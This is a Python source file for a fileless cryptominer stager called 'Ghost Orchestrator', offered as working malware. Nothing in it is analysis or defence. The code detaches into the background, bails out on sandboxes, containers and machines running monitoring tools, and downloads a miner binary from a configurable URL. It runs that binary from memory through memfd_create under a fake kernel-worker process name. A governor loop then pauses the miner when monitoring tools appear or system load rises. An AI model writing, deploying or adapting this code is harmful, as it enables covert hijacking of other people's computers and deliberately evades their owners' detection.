import os
import sys
import time
import struct
import socket
import urllib.request
import urllib.error
import ctypes
import signal

# [Location: Target RAM, Date: $(date)]
# Ghost Orchestrator - Fileless Stager & Executor (with Adaptive Governor)
# Implements EL-S2-SPEC-v2.0: Double-Fork Daemonization, Env Validation, Memfd Execution, Watchdog

# Configuration (Placeholders to be replaced by generate_orchestrator.py)
PAYLOAD_URL = "http://127.0.0.1:8000/ghost_miner"
PROCESS_NAME = "kworker/u16:0-events_unbound"
MIN_CPU = 2
MIN_RAM_MB = 2048
BLACKLIST = ["htop", "top", "nmon", "glances", "strace", "gdb", "ltrace", "wireshark", "tcpdump", "sysdig"]

# Governor Settings
MAX_LOAD = 2.0
CHECK_INTERVAL = 5

def daemonize():
    """Detach the process from the controlling terminal via double-fork."""
    try:
        pid = os.fork()
        if pid > 0:
            sys.exit(0)  # Exit first parent
    except OSError as e:
        sys.exit(1)

    os.chdir("/")
    os.setsid()
    os.umask(0)

    try:
        pid = os.fork()
        if pid > 0:
            sys.exit(0)  # Exit second parent
    except OSError as e:
        sys.exit(1)

    sys.stdout.flush()
    sys.stderr.flush()
    with open('/dev/null', 'r') as f:
        os.dup2(f.fileno(), sys.stdin.fileno())
    with open('/dev/null', 'a+') as f:
        os.dup2(f.fileno(), sys.stdout.fileno())
        os.dup2(f.fileno(), sys.stderr.fileno())

def validate_environment():
    """Perform stealth checks. Returns True if safe."""
    try:
        cpu_count = os.cpu_count() or 1
        if cpu_count < MIN_CPU:
            return False
    except:
        pass

    try:
        with open('/proc/meminfo', 'r') as f:
            for line in f:
                if line.startswith('MemTotal:'):
                    mem_kb = int(line.split()[1])
                    if (mem_kb / 1024) < MIN_RAM_MB:
                        return False
                    break
    except:
        pass

    try:
        with open('/proc/uptime', 'r') as f:
            uptime = float(f.read().split()[0])
            if uptime < 60:
                return False
    except:
        pass

    try:
        pids = [pid for pid in os.listdir('/proc') if pid.isdigit()]
        for pid in pids:
            try:
                with open(f'/proc/{pid}/comm', 'r') as f:
                    comm = f.read().strip()
                    if comm in BLACKLIST:
                        return False
                with open(f'/proc/{pid}/cmdline', 'r') as f:
                    cmdline = f.read().replace('\0', ' ').strip()
                    for bl in BLACKLIST:
                        if bl in cmdline:
                            return False
            except:
                continue
    except:
        pass

    if os.path.exists('/.dockerenv') or os.path.exists('/run/.containerenv'):
        hostname = socket.gethostname()
        if "sandbox" in hostname.lower():
            return False

    return True

def fetch_payload(url):
    """Download the miner binary into a memory buffer."""
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=30) as response:
            return response.read()
    except Exception as e:
        sys.exit(0)

def memory_exec(payload_data, proc_name):
    """Execute the payload from memory using memfd_create."""
    __NR_memfd_create = 319 # x86_64
    MFD_CLOEXEC = 0x0001

    libc = ctypes.CDLL(None)
    syscall = libc.syscall

    # Pin the name in a ctypes buffer so it can't be GC'd before the syscall completes
    name_buf = ctypes.create_string_buffer(proc_name.encode('utf-8'))
    fd = syscall(__NR_memfd_create, name_buf, MFD_CLOEXEC)
    if fd == -1:
        sys.exit(0)

    os.write(fd, payload_data)

    # Reopen as Read-Only to avoid ETXTBSY
    path = f"/proc/self/fd/{fd}"
    try:
        ro_fd = os.open(path, os.O_RDONLY | os.O_CLOEXEC)
    except OSError:
        os.close(fd)
        sys.exit(0)

    os.close(fd) # Close writeable FD

    final_path = f"/proc/self/fd/{ro_fd}"
    args = [proc_name] # argv[0] spoofing

    try:
        os.execve(final_path, args, os.environ)
    except OSError:
        sys.exit(0)

def governor_loop(child_pid):
    """Monitor system load and blacklist processes to manage child miner."""
    suspended = False

    while True:
        try:
            # 1. Check Blacklist Processes
            threat_detected = False
            pids = [pid for pid in os.listdir('/proc') if pid.isdigit()]
            for pid in pids:
                try:
                    with open(f'/proc/{pid}/comm', 'r') as f:
                        comm = f.read().strip()
                        if comm in BLACKLIST:
                            threat_detected = True
                            break
                except:
                    continue

            if threat_detected:
                if not suspended:
                    os.kill(child_pid, signal.SIGSTOP)
                    suspended = True
                time.sleep(CHECK_INTERVAL)
                continue

            # 2. Check Load Average
            try:
                with open('/proc/loadavg', 'r') as f:
                    load_avg = float(f.read().split()[0])
                    if load_avg > MAX_LOAD:
                        if not suspended:
                            os.kill(child_pid, signal.SIGSTOP)
                            suspended = True
                    else:
                        if suspended:
                            os.kill(child_pid, signal.SIGCONT)
                            suspended = False
            except:
                pass

            # Check if child is alive
            os.kill(child_pid, 0) # Raises OSError if dead

            time.sleep(CHECK_INTERVAL)

        except OSError:
            sys.exit(0) # Child dead
        except Exception:
            pass

def main():
    daemonize()

    if not validate_environment():
        sys.exit(0)

    payload = fetch_payload(PAYLOAD_URL)
    if not payload:
        sys.exit(0)

    # Fork to create Governor (Parent) and Miner (Child)
    try:
        pid = os.fork()
    except OSError:
        sys.exit(1)

    if pid == 0:
        # Child Process: Execute Miner
        # This REPLACES the child process image
        memory_exec(payload, PROCESS_NAME)
    else:
        # Parent Process: Become Governor
        # Renaming parent process name is hard in Python without libs, but daemonized anyway.
        governor_loop(pid)

if __name__ == "__main__":
    main()
